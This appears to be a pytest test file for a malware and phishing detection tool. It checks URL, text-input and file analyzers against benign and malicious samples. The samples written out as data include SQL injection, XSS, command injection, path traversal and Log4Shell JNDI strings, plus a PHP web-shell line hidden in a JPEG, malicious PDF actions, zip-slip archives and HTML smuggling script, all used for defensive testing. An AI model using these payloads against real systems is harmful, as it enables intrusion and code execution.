"""Detection quality checks on hand-written (not generated) examples."""
import os

import pytest

from sentinelflow.agents import pipeline as P
from sentinelflow.agents.core import IntelData
from sentinelflow.analysis import data as data_mod
from sentinelflow.analysis import file as file_mod
from sentinelflow.analysis import url as url_mod
from sentinelflow.analysis.common import combine

EICAR = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"


def _risk(a):
    return combine([s.weight for s in a.signals])


@pytest.mark.parametrize("u", ["https://www.google.com/search?q=cats", "https://github.com/user/repo", "wikipedia.org/wiki/Python",
                               "https://my-cool-blog.com/posts/2024/hello", "https://accounts.google.com/signin", "https://pineapple.com"])
def test_benign_urls_not_flagged(u):
    n, err = url_mod.normalize(u)
    assert not err
    assert _risk(url_mod.analyze(n, {"google.com", "github.com", "wikipedia.org"})) < 0.35


@pytest.mark.parametrize("u", ["http://paypal-secure-login.verify-account.xyz/signin.php", "http://192.168.1.5:8080/update.exe",
                               "http://www.apple.com@evil.tk/x", "javascript:alert(1)", "http://2130706433/login", "http://xn--pple-43d.com/verify"])
def test_bad_urls_flagged(u):
    n, err = url_mod.normalize(u)
    assert not err
    assert _risk(url_mod.analyze(n)) >= 0.35


@pytest.mark.parametrize("bad", ["", "   ", "has space.com/x", "a" * 3000])
def test_url_input_validation(bad):
    assert url_mod.normalize(bad)[1]


@pytest.mark.parametrize("t", ["' OR 1=1 --", "admin' UNION SELECT user,pass FROM users--", "<script>alert(1)</script>", "%3Cscript%3Ealert(1)%3C/script%3E",
                               "<img src=x onerror=alert(1)>", "; cat /etc/passwd", "../../../../etc/passwd", "${jndi:ldap://x.tk/a}",
                               '{"user": {"$ne": null}}', "javascript:alert(document.cookie)", "name=a&q=1%27%20OR%20%271%27%3D%271"])
def test_malicious_data_detected(t):
    assert _risk(data_mod.analyze(t)) >= 0.65


@pytest.mark.parametrize("t", ["Hello, my name is O'Brien and I live at 5 Main St.", "Please select a plan and update my profile.",
                               "The union of the two sets is large.", "Meeting at 5; bring the report | thanks",
                               '{"name": "Anita", "age": 31, "comment": "Great service, 5 stars"}', "I love Tom & Jerry's show <3"])
def test_benign_data_not_flagged(t):
    assert _risk(data_mod.analyze(t)) < 0.35


def test_json_field_attribution():
    a = data_mod.analyze('{"name": "bob", "comment": "<script>alert(1)</script>"}')
    sig = next(s for s in a.signals if s.code == "xss_script")
    assert "comment" in sig.detail


def test_file_detection():
    assert any(s.code == "eicar" for s in file_mod.analyze("a.txt", EICAR).signals)
    exe = file_mod.analyze("invoice.pdf.exe", b"MZ" + os.urandom(2000))
    assert {"double_ext", "pe_header"} <= {s.code for s in exe.signals}
    disguised = file_mod.analyze("photo.jpg", b"MZ" + os.urandom(2000))
    assert any(s.code == "disguised_exe" for s in disguised.signals)
    assert _risk(file_mod.analyze("notes.txt", b"just some notes\n" * 50)) < 0.1
    png = file_mod.analyze("x.png", b"\x89PNG\r\n\x1a\n" + os.urandom(4000))
    assert _risk(png) < 0.35


def test_zip_slip_and_macro():
    import io, zipfile
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("../../evil.sh", "x")
        z.writestr("word/vbaProject.bin", b"\x00" * 10)
        z.writestr("word/document.xml", "<w:document/>")
    codes = {s.code for s in file_mod.analyze("d.docm", buf.getvalue()).signals}
    assert {"zip_slip", "macro"} <= codes


def test_full_pipeline_verdicts(registry):
    from sentinelflow.db import User, init_db, session_scope, reset_engine
    # uses the temp DB configured in conftest
    reset_engine(); init_db()
    intel = IntelData()
    with session_scope() as db:
        u = User(username="pipe", password_hash="x", role="user"); db.add(u); db.commit()
        cases = [
            (P.subject_for_url("https://www.google.com/search?q=hi"), "SAFE"),
            (P.subject_for_url("http://paypal-secure-login.verify-account.xyz/signin.php"), "MALICIOUS"),
            (P.subject_for_url("http://malware-demo.test/x"), "MALICIOUS"),  # blocklist
            (P.subject_for_data("Name: Asha\nMessage: Please update my address."), "SAFE"),
            (P.subject_for_data("' OR 1=1 --"), "MALICIOUS"),
            (P.subject_for_file("eicar.txt", EICAR), "MALICIOUS"),
            (P.subject_for_file("readme.txt", b"hello there\n" * 30), "SAFE"),
        ]
        for subj, expected in cases:
            scan = P.scan_and_store(db, u, subj, registry, intel)
            assert scan.verdict == expected, (subj.label, scan.verdict, scan.risk)
            assert {r.agent for r in scan.runs} == {"intel", "signature", "ml", "verdict"}


def test_input_errors():
    with pytest.raises(P.InputError):
        P.subject_for_data("   ")
    with pytest.raises(P.InputError):
        P.subject_for_file("a.bin", b"")
    with pytest.raises(P.InputError):
        P.subject_for_url("not a url with spaces")


# ---------------------------------------------------------------- photos, PDFs, Office, RTF, SVG
import io
import struct
import zipfile
import zlib


def _png(w=4, h=4, extra=b""):
    def ch(t, d):
        return struct.pack(">I", len(d)) + t + d + struct.pack(">I", zlib.crc32(t + d) & 0xFFFFFFFF)
    raw = b"".join(b"\x00" + b"\x80" * w * 3 for _ in range(h))
    return b"\x89PNG\r\n\x1a\n" + ch(b"IHDR", struct.pack(">IIBBBBB", w, h, 8, 2, 0, 0, 0)) + ch(b"IDAT", zlib.compress(raw)) + ch(b"IEND", b"") + extra


JPG = (b"\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00" + b"\xff\xc0\x00\x0b\x08\x00\x10\x00\x10\x01\x01\x11\x00"
       + b"\xff\xda\x00\x08\x01\x01\x00\x00\x3f\x00" + os.urandom(300).replace(b"\xff", b"\x01") + b"\xff\xd9")
GIF = b"GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\xff\xff\xff,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;"


def codes(name, data):
    return {s.code for s in file_mod.analyze(name, data).signals}


def test_genuine_photos_are_clean():
    for name, blob in (("a.png", _png()), ("a.jpg", JPG), ("a.gif", GIF), ("padded.png", _png(extra=b"\x00" * 200))):
        assert _risk(file_mod.analyze(name, blob)) < 0.1, name


def test_photos_with_hidden_payloads_are_caught():
    assert "img_hidden_exe" in codes("holiday.png", _png(extra=b"MZ" + os.urandom(2000)))
    assert "img_hidden_archive" in codes("trip.jpg", JPG + b"PK\x03\x04" + os.urandom(500))
    assert "img_hidden_exe" in codes("x.gif", GIF + b"MZ" + os.urandom(900))
    assert "img_trailing_data" in codes("big.png", _png(extra=os.urandom(1000)))
    assert "polyglot" in codes("meta.jpg", JPG[:20] + b"<?php system($_GET['c']); ?>" + JPG[20:])
    assert "img_pixel_bomb" in codes("bomb.png", _png().replace(struct.pack(">II", 4, 4), struct.pack(">II", 20000, 20000), 1))
    assert "disguised_exe" in codes("photo.jpg", b"MZ" + os.urandom(1500))
    assert _risk(file_mod.analyze("holiday.png", _png(extra=b"MZ" + os.urandom(2000)))) >= 0.65


def test_svg_active_content():
    assert "svg_script" in codes("logo.svg", b'<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>')
    assert "svg_handler" in codes("logo.svg", b'<svg xmlns="http://www.w3.org/2000/svg" onload="x()"><rect/></svg>')
    assert _risk(file_mod.analyze("ok.svg", b'<svg xmlns="http://www.w3.org/2000/svg"><circle r="5"/></svg>')) == 0


def test_pdf_checks():
    clean = b"%PDF-1.4\n1 0 obj<</Type/Catalog>>endobj\n%%EOF"
    assert _risk(file_mod.analyze("a.pdf", clean)) == 0
    evil = b"%PDF-1.4\n1 0 obj<</Type/Catalog/OpenAction 2 0 R>>endobj 2 0 obj<</S/J#61vaScript/JS(app.alert(1))>>endobj"
    c = codes("a.pdf", evil)
    assert {"pdf_obfuscated", "pdf_js"} <= c and _risk(file_mod.analyze("a.pdf", evil)) >= 0.65
    assert "pdf_launch" in codes("a.pdf", b"%PDF-1.4 1 0 obj<</S/Launch/F(cmd.exe)>>endobj")
    assert "pdf_uri_exec" in codes("a.pdf", b"%PDF-1.4 1 0 obj<</S/URI/URI(http://x.tk/setup.exe)>>endobj")


def test_office_and_rtf_exploit_indicators():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("word/document.xml", "<w/>")
        z.writestr("word/embeddings/oleObject1.bin", b"xx Equation.3 yy")
    assert "equation_exploit" in codes("letter.docx", buf.getvalue())
    clean = io.BytesIO()
    with zipfile.ZipFile(clean, "w") as z:
        z.writestr("word/document.xml", "<w:document>hello</w:document>")
    assert _risk(file_mod.analyze("letter.docx", clean.getvalue())) == 0
    assert "rtf_object" in codes("a.rtf", b"{\\rtf1{\\object\\objemb{\\*\\objdata 0105}}}")
    assert _risk(file_mod.analyze("a.rtf", b"{\\rtf1\\ansi hello world}")) == 0
    assert "equation_exploit" in codes("old.doc", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 100 + b"Equation.3" + b"\x00" * 100)


def test_html_smuggling_detected():
    html = b"<script>var b=new Blob([data],{type:'application/zip'});var a=document.createElement('a');a.href=URL.createObjectURL(b);a.download='invoice.zip';a.click();</script>"
    assert "html_smuggling" in codes("invoice.html", html)
